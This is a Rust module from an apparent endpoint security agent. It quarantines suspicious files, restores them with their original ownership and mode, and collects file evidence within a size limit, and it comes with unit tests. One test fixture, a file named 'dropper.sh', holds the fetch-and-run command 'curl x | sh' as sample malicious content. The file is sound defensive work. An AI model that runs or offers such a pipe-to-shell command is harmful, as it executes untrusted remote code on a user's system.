//! Quarantine, restore and collect. Quarantined files move into a root-only
//! directory under the state dir, unreadable and unexecutable, with a record
//! of where they came from so restore can put them back as they were.

use std::io::{self, Read};
use std::os::unix::fs::{MetadataExt, PermissionsExt};
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};
use serde_json::json;

use crate::events::rfc3339;
use crate::proc::sha256_file;
use crate::respond::{Ctx, Outcome};

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct QuarantineRecord {
    pub id: String,
    pub original_path: String,
    pub mode: u32,
    pub uid: u32,
    pub gid: u32,
    pub sha256: String,
    pub size: u64,
    pub quarantined: String,
}

fn qdir(state: &Path) -> io::Result<PathBuf> {
    let d = state.join("quarantine");
    std::fs::create_dir_all(&d)?;
    std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o700))?;
    Ok(d)
}

/// The agent's own files are never quarantined or collected through itself.
fn refused(ctx: &Ctx<'_>, path: &Path) -> Option<String> {
    let canon = path.canonicalize().ok()?;
    if canon.starts_with(ctx.state_dir.canonicalize().unwrap_or_default()) {
        return Some("that path is the agent's own state".into());
    }
    if std::env::current_exe()
        .ok()
        .and_then(|e| e.canonicalize().ok())
        == Some(canon)
    {
        return Some("that path is the agent itself".into());
    }
    None
}

/// Moves a file across filesystems when rename cannot: copy, sync, remove.
fn move_file(from: &Path, to: &Path) -> io::Result<()> {
    match std::fs::rename(from, to) {
        Ok(()) => Ok(()),
        Err(e) if e.raw_os_error() == Some(libc::EXDEV) => {
            std::fs::copy(from, to)?;
            std::fs::File::open(to)?.sync_all()?;
            std::fs::remove_file(from)
        }
        Err(e) => Err(e),
    }
}

pub fn quarantine(ctx: &mut Ctx<'_>, path: &str) -> io::Result<Outcome> {
    let p = Path::new(path);
    let meta = std::fs::symlink_metadata(p)?;
    if !meta.file_type().is_file() {
        return Ok(Outcome::failed(format!(
            "{path} is not a regular file; only files are quarantined"
        )));
    }
    if let Some(why) = refused(ctx, p) {
        return Ok(Outcome::failed(why));
    }
    let sha256 =
        sha256_file(p, u64::MAX).ok_or_else(|| io::Error::other("cannot read the file"))?;
    let id = uuid::Uuid::now_v7().simple().to_string();
    let dir = qdir(&ctx.state_dir)?;
    let held = dir.join(&id);
    move_file(p, &held)?;
    std::fs::set_permissions(&held, std::fs::Permissions::from_mode(0o000))?;
    let rec = QuarantineRecord {
        id: id.clone(),
        original_path: path.to_owned(),
        mode: meta.mode() & 0o7777,
        uid: meta.uid(),
        gid: meta.gid(),
        sha256: sha256.clone(),
        size: meta.len(),
        quarantined: rfc3339(ctx.now),
    };
    std::fs::write(
        dir.join(format!("{id}.json")),
        serde_json::to_vec_pretty(&rec)?,
    )?;
    Ok(Outcome::done(serde_json::to_value(&rec)?))
}

pub fn restore(ctx: &mut Ctx<'_>, id: &str) -> io::Result<Outcome> {
    let dir = qdir(&ctx.state_dir)?;
    let rec_path = dir.join(format!("{id}.json"));
    let rec: QuarantineRecord = match std::fs::read(&rec_path) {
        Ok(b) => serde_json::from_slice(&b)?,
        Err(e) if e.kind() == io::ErrorKind::NotFound => {
            return Ok(Outcome::failed(format!(
                "no quarantined file has the id {id}"
            )));
        }
        Err(e) => return Err(e),
    };
    let target = Path::new(&rec.original_path);
    if std::fs::symlink_metadata(target).is_ok() {
        return Ok(Outcome::failed(format!(
            "{} exists again; move it away before restoring",
            rec.original_path
        )));
    }
    let held = dir.join(id);
    std::fs::set_permissions(&held, std::fs::Permissions::from_mode(0o600))?;
    move_file(&held, target)?;
    std::os::unix::fs::chown(target, Some(rec.uid), Some(rec.gid))?;
    std::fs::set_permissions(target, std::fs::Permissions::from_mode(rec.mode))?;
    std::fs::remove_file(&rec_path)?;
    Ok(Outcome::done(
        json!({"path": rec.original_path, "sha256": rec.sha256, "mode": format!("{:o}", rec.mode)}),
    ))
}

pub fn collect(ctx: &mut Ctx<'_>, path: &str) -> io::Result<Outcome> {
    let p = Path::new(path);
    let meta = std::fs::metadata(p)?;
    if !meta.is_file() {
        return Ok(Outcome::failed(format!("{path} is not a regular file")));
    }
    if let Some(why) = refused(ctx, p) {
        return Ok(Outcome::failed(why));
    }
    let cap = ctx.policy.collect_max_bytes;
    if meta.len() > cap {
        return Ok(Outcome::failed(format!(
            "{path} is {} bytes, above the policy's collect limit of {cap}",
            meta.len()
        )));
    }
    let mut data = Vec::new();
    std::fs::File::open(p)?
        .take(cap + 1)
        .read_to_end(&mut data)?;
    if data.len() as u64 > cap {
        return Ok(Outcome::failed(format!(
            "{path} grew past the collect limit"
        )));
    }
    let mut o = Outcome::done(json!({
        "path": path,
        "size": data.len(),
        "mode": format!("{:o}", meta.mode() & 0o7777),
        "uid": meta.uid(),
        "mtime": meta.mtime(),
    }));
    o.file = Some(data);
    Ok(o)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::respond::tests::Harness;
    use secops_core::agent::Action;

    #[test]
    fn quarantine_hides_the_file_and_restore_puts_it_back_as_it_was() {
        let mut h = Harness::new();
        let work = tempfile::tempdir().unwrap();
        let f = work.path().join("dropper.sh");
        std::fs::write(&f, "#!/bin/sh\ncurl x | sh\n").unwrap();
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o755)).unwrap();
        let path = f.to_string_lossy().into_owned();
        let o = h.run(Action::Quarantine { path: path.clone() });
        assert!(o.ok, "{:?}", o.output);
        assert!(!f.exists());
        let id = o.output["id"].as_str().unwrap().to_owned();
        assert_eq!(o.output["mode"], 0o755);
        let held = h.state.path().join("quarantine").join(&id);
        assert_eq!(std::fs::metadata(&held).unwrap().mode() & 0o777, 0);
        let qmode = std::fs::metadata(h.state.path().join("quarantine"))
            .unwrap()
            .mode();
        assert_eq!(qmode & 0o777, 0o700);

        std::fs::write(&f, "new").unwrap();
        let o = h.run(Action::Restore {
            quarantine_id: id.clone(),
        });
        assert!(!o.ok, "will not overwrite");
        std::fs::remove_file(&f).unwrap();
        let o = h.run(Action::Restore {
            quarantine_id: id.clone(),
        });
        assert!(o.ok, "{:?}", o.output);
        assert_eq!(
            std::fs::read_to_string(&f).unwrap(),
            "#!/bin/sh\ncurl x | sh\n"
        );
        assert_eq!(std::fs::metadata(&f).unwrap().mode() & 0o777, 0o755);
        let o = h.run(Action::Restore { quarantine_id: id });
        assert!(
            o.output["error"]
                .as_str()
                .unwrap()
                .contains("no quarantined file")
        );
    }

    #[test]
    fn quarantine_refuses_directories_links_and_the_agents_own_state() {
        let mut h = Harness::new();
        let work = tempfile::tempdir().unwrap();
        let o = h.run(Action::Quarantine {
            path: work.path().to_string_lossy().into_owned(),
        });
        assert!(!o.ok);
        let link = work.path().join("l");
        std::os::unix::fs::symlink("/etc/hostname", &link).unwrap();
        assert!(
            !h.run(Action::Quarantine {
                path: link.to_string_lossy().into_owned()
            })
            .ok
        );
        let own = h.state.path().join("identity.json");
        std::fs::write(&own, "{}").unwrap();
        let o = h.run(Action::Quarantine {
            path: own.to_string_lossy().into_owned(),
        });
        assert!(o.output["error"].as_str().unwrap().contains("agent's own"));
    }

    #[test]
    fn collect_returns_the_bytes_within_the_policy_limit() {
        let mut h = Harness::new();
        let work = tempfile::tempdir().unwrap();
        let f = work.path().join("evidence.bin");
        std::fs::write(&f, vec![7u8; 100]).unwrap();
        h.policy.collect_max_bytes = 100;
        let o = h.run(Action::CollectFile {
            path: f.to_string_lossy().into_owned(),
        });
        assert!(o.ok);
        assert_eq!(o.file.unwrap().len(), 100);
        h.policy.collect_max_bytes = 99;
        let o = h.run(Action::CollectFile {
            path: f.to_string_lossy().into_owned(),
        });
        assert!(
            o.output["error"]
                .as_str()
                .unwrap()
                .contains("collect limit")
        );
        let o = h.run(Action::CollectFile {
            path: "/nonexistent/x".into(),
        });
        assert!(!o.ok);
    }
}
